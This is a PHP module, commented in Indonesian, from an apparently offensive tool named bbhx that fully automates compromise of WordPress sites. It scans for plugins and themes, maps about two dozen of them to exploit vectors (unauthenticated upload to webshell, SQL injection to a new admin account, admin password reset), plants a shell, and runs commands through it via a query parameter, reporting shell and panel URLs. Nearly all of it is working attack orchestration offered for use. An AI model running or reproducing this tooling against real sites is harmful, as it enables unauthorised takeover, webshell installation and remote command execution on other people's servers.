<?php
/**
 * bbhx — auto
 * orkestrasi FULL AUTO: scan -> plan -> inject (shell / admin / reset / info) -> info -> cmd.
 *
 * Action `auto` (alias `exploit`) ngejalanin semua tahap tanpa perlu milih modul manual:
 *   1) scan        recon lengkap (cmd_scan: WP, plugin+versi, theme, user, uploads, checks, vuln hits)
 *   2) plan        vektor dari vuln_db + plugin terdeteksi, diurut, difilter --only / --skip
 *   3) inject      acquire_shell(): semua modul unauth + core wp2shell + admin baru/reset + login + upload/editor
 *                  plus auto-inject non-shell (ics-calendar args injection) kalau plugin terdeteksi
 *   4) info        shell_quick_info() (PHP/user/WP/SAPI/shell v)
 *   5) cmd         `whoami` (atau --auto-cmd "CMD") lewat shell yang didapat
 *   6) laporan     ringkasan tahap (ok / fail / skip), shell URL + panel URL, JSON record `auto`
 *
 * --dry-run berhenti setelah plan (scan + plan doang, tanpa request inject).
 * --only a,b / --skip a,b filter vektor (slug plugin, `wp2shell`/`core`, `ics-calendar`).
 */

/** vektor per slug: jenis dampak + metode singkat */
function auto_vector_map() {
    return [
        'wp-file-manager'      => ['kind' => 'shell', 'method' => 'elFinder unauth upload -> shell'],
        'simple-file-list'     => ['kind' => 'shell', 'method' => 'upload .png -> rename .php -> shell'],
        'revslider'            => ['kind' => 'shell', 'method' => 'update_plugin zip upload -> shell'],
        'wp-symposium'         => ['kind' => 'shell', 'method' => 'UploadHandler unauth upload -> shell'],
        'pro-elements'         => ['kind' => 'shell', 'method' => 'Elementor Form upload timing -> shell'],
        'elementor-pro'        => ['kind' => 'shell', 'method' => 'Elementor Form upload timing -> shell'],
        'forminator'           => ['kind' => 'shell', 'method' => 'forged Select upload -> shell'],
        'ninja-forms-uploads'  => ['kind' => 'shell', 'method' => 'temp-name traversal upload -> shell'],
        'activitypub'          => ['kind' => 'shell', 'method' => 'emoji cache upload -> shell (butuh payload server)'],
        'gravityforms'         => ['kind' => 'shell', 'method' => 'form upload -> polyglot/php'],
        'wp-rocket'            => ['kind' => 'shell', 'method' => 'beacon font Host Fonts Locally -> shell (butuh payload TLS server)'],
        'locateandfilter'      => ['kind' => 'shell', 'method' => 'cache-preview.json include -> shell (Linux)'],
        'flozen-theme'         => ['kind' => 'shell', 'method' => 'font upload zip (wp_handle_upload + zip_packet_font) -> unzip uploads/nasa-custom-fonts -> shell'],
        'zella-theme'          => ['kind' => 'shell', 'method' => 'font upload zip (wp_handle_upload + zip_packet_font) -> unzip uploads/nasa-custom-fonts -> shell'],
        'wp2shell'             => ['kind' => 'admin', 'method' => 'REST batch desync + SQLi -> admin baru'],
        'acf-extended'         => ['kind' => 'admin', 'method' => 'form[render] callable -> admin baru'],
        'the-events-calendar'  => ['kind' => 'reset', 'method' => 'komentar event gadget -> reset password admin'],
        'ics-calendar'         => ['kind' => 'info',  'method' => 'AJAX args injection (feed/SSRF/opsi; bukan shell)'],
        'elementor'            => ['kind' => 'info',  'method' => 'Contributor+ stored XSS (butuh login)'],
        'header-footer-elementor' => ['kind' => 'info', 'method' => 'unauth shortcode exec via search query (probe read-only; belum jalur shell)'],
        'hostinger-reach'      => ['kind' => 'info',  'method' => 'unauth contact list/tag manipulation via REST (butuh akun Reach)'],
        'litespeed-cache'      => ['kind' => 'info',  'method' => 'cache exposure / Admin+ multisite settings (bukan shell)'],
        'modern-cart'          => ['kind' => 'info',  'method' => 'Shop Manager+ stored XSS / input validation (bukan shell)'],
        'woocommerce'          => ['kind' => 'info',  'method' => 'Shop Manager+/Editor+ XSS, priv esc, cache exposure (butuh login)'],
        'woocommerce-payments' => ['kind' => 'info',  'method' => 'stored XSS via order note intent_id (butuh akses)'],
        'wp-live-chat-support' => ['kind' => 'info',  'method' => 'stored XSS autoconfigure callus_url (butuh nonce) / check_update'],
        'core'                 => ['kind' => 'info',  'method' => 'core CVE (SQLi/injection; butuh kredensial)'],
    ];
}

/** "a, b ,c" -> ['a','b','c'] (lowercase, unik) */
function auto_list_opt($v) {
    $out = [];
    foreach (explode(',', strtolower((string) $v)) as $x) {
        $x = trim($x);
        if ($x !== '' && !in_array($x, $out, true)) $out[] = $x;
    }
    return $out;
}

/** slug diizinkan? hormati --only / --skip (alias: wp2shell<->core, wp-file-manager<->elfinder) */
function auto_slug_allowed($slug, array $opts) {
    $slug = strtolower((string) $slug);
    $alias = ['wp2shell' => ['wp2shell', 'core'], 'wp-file-manager' => ['wp-file-manager', 'elfinder']];
    $names = $alias[$slug] ?? [$slug];
    $only = auto_list_opt($opts['only'] ?? '');
    $skip = auto_list_opt($opts['skip'] ?? '');
    if ($only) {
        $hit = false;
        foreach ($names as $n) if (in_array($n, $only, true)) { $hit = true; break; }
        if (!$hit) return false;
    }
    foreach ($names as $n) if (in_array($n, $skip, true)) return false;
    return true;
}

/** slug vektor dari target hit (mis. "locateandfilter 1.7" -> locateandfilter, "core 7.0.1" -> wp2shell kalau rentang) */
function auto_hit_slug(array $hit, $wpVersion) {
    $t = (string) ($hit['target'] ?? '');
    if (stripos($t, 'core') === 0) {
        return (function_exists('w2s_version_affected') && w2s_version_affected($wpVersion)) ? 'wp2shell' : 'core';
    }
    if (preg_match('/^([A-Za-z0-9_.-]+)/', $t, $m)) return strtolower($m[1]);
    return strtolower($t);
}

/**
 * Susun rencana vektor dari vuln hits.
 * @return array daftar entri: slug, target, version, cve, kind, method, enabled, skip_reason, note
 */
function auto_plan(array $recon, array $hits, array $opts) {
    $map = auto_vector_map();
    $plugins = $recon['plugins'] ?? [];
    $plan = [];
    $seen = [];
    foreach ($hits as $v) {
        $slug = auto_hit_slug($v, $recon['wp']['version'] ?? null);
        if (isset($seen[$slug])) continue;
        $seen[$slug] = true;
        $vec = $map[$slug] ?? ['kind' => 'info', 'method' => 'CVE di DB bawaan (belum ada modul otomatis)'];
        $enabled = auto_slug_allowed($slug, $opts);
        $skipReason = '';
        if (!$enabled) {
            $only = auto_list_opt($opts['only'] ?? '');
            $skip = auto_list_opt($opts['skip'] ?? '');
            $skipReason = $only ? 'tidak ada di --only' : 'di --skip';
        }
        $ver = $plugins[$slug]['version'] ?? ($recon['themes'][$slug]['version'] ?? null);
        if ($slug === 'wp2shell' || $slug === 'core') $ver = $recon['wp']['version'] ?? null;
        $plan[] = [
            'slug' => $slug,
            'target' => (string) ($v['target'] ?? $slug),
            'version' => $ver,
            'cve' => (string) ($v['cve'] ?? ''),
            'kind' => $vec['kind'],
            'method' => $vec['method'],
            'enabled' => $enabled,
            'skip_reason' => $skipReason,
            'note' => !empty($v['unknown_version']) ? 'versi tidak diketahui -> tetap dicoba, bisa false positive' : '',
        ];
    }
    // plugin/tema dengan vektor dikenal tapi tidak ada di vuln hits (mis. DB gak punya entri)
    foreach ($map as $slug => $vec) {
        if (isset($seen[$slug]) || $slug === 'core' || $slug === 'wp2shell') continue;
        $inPlugins = isset($plugins[$slug]);
        $inThemes  = isset($recon['themes'][$slug]);
        if (!$inPlugins && !$inThemes) continue;
        // tema: kalau versi diketahui & gak masuk hits (mis. sudah ditambal) -> jangan dimasukin plan
        if ($inThemes && !$inPlugins) {
            $tver = $recon['themes'][$slug]['version'] ?? null;
            if ($tver !== null) continue;
            $ver = null;
        } else {
            $ver = $plugins[$slug]['version'] ?? null;
        }
        // ics-calendar punya cek versi sendiri (fixed 12.4.0) walau DB max sama
        $seen[$slug] = true;
        $enabled = auto_slug_allowed($slug, $opts);
        $plan[] = [
            'slug' => $slug,
            'target' => $slug . ($ver ? ' ' . $ver : ''),
            'version' => $ver,
            'cve' => '',
            'kind' => $vec['kind'],
            'method' => $vec['method'],
            'enabled' => $enabled,
            'skip_reason' => $enabled ? '' : ((auto_list_opt($opts['only'] ?? '')) ? 'tidak ada di --only' : 'di --skip'),
            'note' => 'tidak ada di vuln_db (vektor tetap dicoba kalau modul punya cek versi sendiri)',
        ];
    }
    return $plan;
}

/** ada vektor shell/admin/reset yang aktif? kalau gak ada (mis. --only ics-calendar), acquire_shell dilewati. */
function auto_has_shell_vector(array $plan, array $opts) {
    foreach ($plan as $p) {
        if (!empty($p['enabled']) && in_array($p['kind'], ['shell', 'admin', 'reset'], true)) return true;
    }
    // kredensial manual (-U/-P) tetap dianggap vektor login
    if (!empty($opts['users']) && !empty($opts['pass'])) return true;
    return false;
}

/** auto-inject khusus ICS Calendar (non-shell): args injection via data-args key. null kalau plugin tidak terdeteksi & tidak dipaksa --only. */
function auto_ics_stage(Http $h, array $opts, array $recon) {
    $forced = in_array('ics-calendar', auto_list_opt($opts['only'] ?? ''), true);
    if (!isset($recon['plugins']['ics-calendar']) && !$forced) return null;
    head('AUTO ICS INJECT');
    if (!auto_slug_allowed('ics-calendar', $opts)) {
        dim('ics-calendar di-skip (--only/--skip)');
        return ['status' => 'skip', 'detail' => 'di-skip --only/--skip', 'version' => null];
    }
    $ver = ics_version($h);
    if ($ver !== null && !ics_ver_vuln($ver)) {
        warn('ics-calendar ' . $ver . ' sudah ditambal (butuh <= 12.3.2; fixed 12.4.0)');
        return ['status' => 'skip', 'detail' => 'ics-calendar ' . $ver . ' patched', 'version' => $ver];
    }
    $keys = [];
    if (!empty($opts['args_key'])) {
        $k = strtolower(trim((string) $opts['args_key']));
        if (ics_valid_key($k)) $keys = [$k];
    } else {
        $page = !empty($opts['page']) ? (string) $opts['page'] : '/';
        $pr = $h->request($h->u($page));
        $keys = ics_extract_keys($pr['body']);
        dim('halaman ' . $page . ' (code ' . $pr['code'] . '): ' . count($keys) . ' data-args key');
    }
    if (!$keys) {
        warn('data-args key ICS tidak ketemu (pakai --page PATH halaman berisi kalender, atau --args-key HEX)');
        return ['status' => 'fail', 'detail' => 'data-args key tidak ketemu', 'version' => $ver];
    }
    $marker = ics_marker();
    $inject = [
        'title' => $marker,
        'view' => (!empty($opts['view'])) ? (string) $opts['view'] : 'month',
    ];
    if (!empty($opts['ics_url'])) $inject['url'] = (string) $opts['ics_url'];
    foreach ($keys as $key) {
        $d = '';
        if (ics_inject_check($h, $key, $inject, $marker, $d)) {
            ok('args injection OK (key ' . $key . '): ' . $d);
            return ['status' => 'ok', 'detail' => 'key ' . $key . ' title=' . $marker, 'version' => $ver, 'key' => $key, 'marker' => $marker];
        }
        dim('key ' . $key . ' tidak kena (' . $d . ')');
    }
    warn('args injection gagal di semua key');
    return ['status' => 'fail', 'detail' => 'args injection gagal', 'version' => $ver];
}

/** FULL AUTO: scan -> plan -> inject -> info -> cmd -> laporan. */
function cmd_auto(Http $h, array $opts) {
    global $G;
    $t0 = microtime(true);
    $stages = [];

    head('AUTO: SCAN -> INJECT');
    $recon = cmd_scan($h, $opts);
    record('target', $h->base);
    $hits = vuln_hits($recon['plugins'] ?? [], $recon['wp']['version'] ?? null, $recon['themes'] ?? []);
    $stages[] = ['stage' => 'scan', 'status' => 'ok', 'detail' => count($recon['plugins'] ?? []) . ' plugin, ' . count($recon['themes'] ?? []) . ' tema, ' . count($hits) . ' hit DB'];
    if (!empty($recon['wp']['version'])) record('wp_version', $recon['wp']['version']);

    $plan = auto_plan($recon, $hits, $opts);
    record('auto_plan', $plan);
    head('AUTO PLAN (' . count($plan) . ' vektor)');
    if (!$plan) warn('tidak ada vektor dari DB bawaan / plugin dikenal' . ((!empty($opts['users']) && !empty($opts['pass'])) ? ' -> lanjut jalur kredensial -U/-P' : ''));
    foreach ($plan as $i => $p) {
        $line = sprintf('%d. %s%s — %s [%s]', $i + 1, $p['slug'], $p['version'] ? ' ' . $p['version'] : '', $p['method'], $p['kind']);
        if ($p['enabled']) info($line);
        else dim($line . ' (skip: ' . $p['skip_reason'] . ')');
        if (!empty($p['note']) && $p['enabled']) dim('   catatan: ' . $p['note']);
    }

    if (!empty($opts['dry_run'])) {
        ok('dry-run: scan + plan selesai, inject dilewati');
        record('auto', ['stages' => $stages, 'dry_run' => true, 'secs' => round(microtime(true) - $t0, 1)]);
        return;
    }

    $shell = null;
    $si = null;
    $ics = null;
    $runShell = auto_has_shell_vector($plan, $opts);

    if ($runShell) {
        head('AUTO INJECT');
        $shell = acquire_shell($h, $opts, $recon);
        if ($shell) {
            $stages[] = ['stage' => 'inject', 'status' => 'ok', 'detail' => $shell['url'] . ' [' . $shell['type'] . ']'];
        } else {
            $stages[] = ['stage' => 'inject', 'status' => 'fail', 'detail' => 'tidak ada jalur shell/akun yang berhasil'];
        }
    } else {
        warn('tidak ada vektor shell/admin yang aktif -> tahap inject shell dilewati');
        $stages[] = ['stage' => 'inject', 'status' => 'skip', 'detail' => 'tidak ada vektor shell/admin (--only/--skip)'];
    }

    // non-shell injection: ICS Calendar args injection (kalau plugin terdeteksi / dipaksa --only)
    $ics = auto_ics_stage($h, $opts, $recon);
    if ($ics !== null) {
        $stages[] = ['stage' => 'ics_inject', 'status' => $ics['status'], 'detail' => $ics['detail']];
        record('ics_inject', $ics);
    }

    if ($shell) {
        head('SHELL OK');
        $si = shell_quick_info($h, $shell['url']);
        bbhx_box('ACCESS GRANTED', [
            'target' => $h->base,
            'shell'  => $shell['url'],
            'method' => $shell['type'],
            'info'   => $si ? shell_info_line($si) : 'n/a',
        ], 'g');
        ok($shell['url'] . '  [' . $shell['type'] . ']');
        if ($si) {
            record('shell_info', $si);
            $stages[] = ['stage' => 'info', 'status' => 'ok', 'detail' => shell_info_line($si)];
        } else {
            $stages[] = ['stage' => 'info', 'status' => 'skip', 'detail' => 'shell tidak merespons ?bbhx=info (shell v1?)'];
        }

        $cmd = ($opts['auto_cmd'] !== null && $opts['auto_cmd'] !== '') ? (string) $opts['auto_cmd'] : 'whoami';
        head('AUTO CMD: ' . $cmd);
        $r = $h->request($shell['url'] . (has($shell['url'], '?') ? '&' : '?') . 'bbhx=' . urlencode($cmd));
        $out = rtrim((string) $r['body']);
        if (!$G['json']) fwrite(STDOUT, $out . PHP_EOL);
        record('auto_cmd', ['cmd' => $cmd, 'code' => $r['code'], 'output' => (string) $r['body']]);
        $stages[] = ['stage' => 'cmd', 'status' => ($r['code'] === 200 && $out !== '') ? 'ok' : ($r['code'] === 200 ? 'skip' : 'fail'),
            'detail' => $cmd . ' -> code ' . $r['code'] . ($out !== '' ? ' output=' . substr(preg_replace('/\s+/', ' ', $out), 0, 120) : ' output kosong')];

        dim('pakai: ' . $shell['url'] . '?bbhx=<command>');
        $pkey = (string) ($shell['key'] ?? shell_state_key($h, $shell['url']));
        dim('panel: ' . shell_url_action($shell['url'], 'panel', ['k' => $pkey]));
        if ($si && (int) ($si['shell_version'] ?? 2) < 4) dim('upgrade ke shell v4: php bbhx.php -u ' . $h->base . ' upgrade');
        record('shell', $shell);
    } else {
        record('shell', null);
    }

    $secs = round(microtime(true) - $t0, 1);
    head('AUTO SELESAI (' . $secs . ' dtk)');
    foreach ($stages as $s) {
        $line = sprintf('%-10s %-4s %s', $s['stage'], $s['status'], $s['detail']);
        if ($s['status'] === 'ok') ok($line);
        elseif ($s['status'] === 'skip') dim($line);
        else warn($line);
    }
    $okAny = ($shell !== null) || ($ics !== null && $ics['status'] === 'ok');
    record('auto', ['stages' => $stages, 'secs' => $secs, 'shell' => $shell ?: null, 'ics_inject' => $ics]);
    if ($okAny) {
        ok('auto selesai: ' . ($shell ? 'shell siap di ' . $shell['url'] : 'info-inject OK') . ($ics && $ics['status'] === 'ok' ? ' + ics args injection OK' : ''));
    } else {
        bbhx_box('ACCESS DENIED', [
            'result' => 'tidak ada shell / inject yang berhasil (' . $secs . ' dtk)',
            'tip'    => 'cek kredensial (-U/-P), lihat --dry-run, atau --only <slug>',
        ], 'r');
        bad('auto gagal (' . $secs . ' dtk): tidak ada shell / inject yang berhasil');
        dim('coba: cek kredensial (-U/-P), lihat --dry-run untuk plan, atau --only <slug> buat vektor tertentu');
        exit(1);
    }
}

/** alias lama: exploit = auto */
function cmd_exploit(Http $h, array $opts) {
    cmd_auto($h, $opts);
}
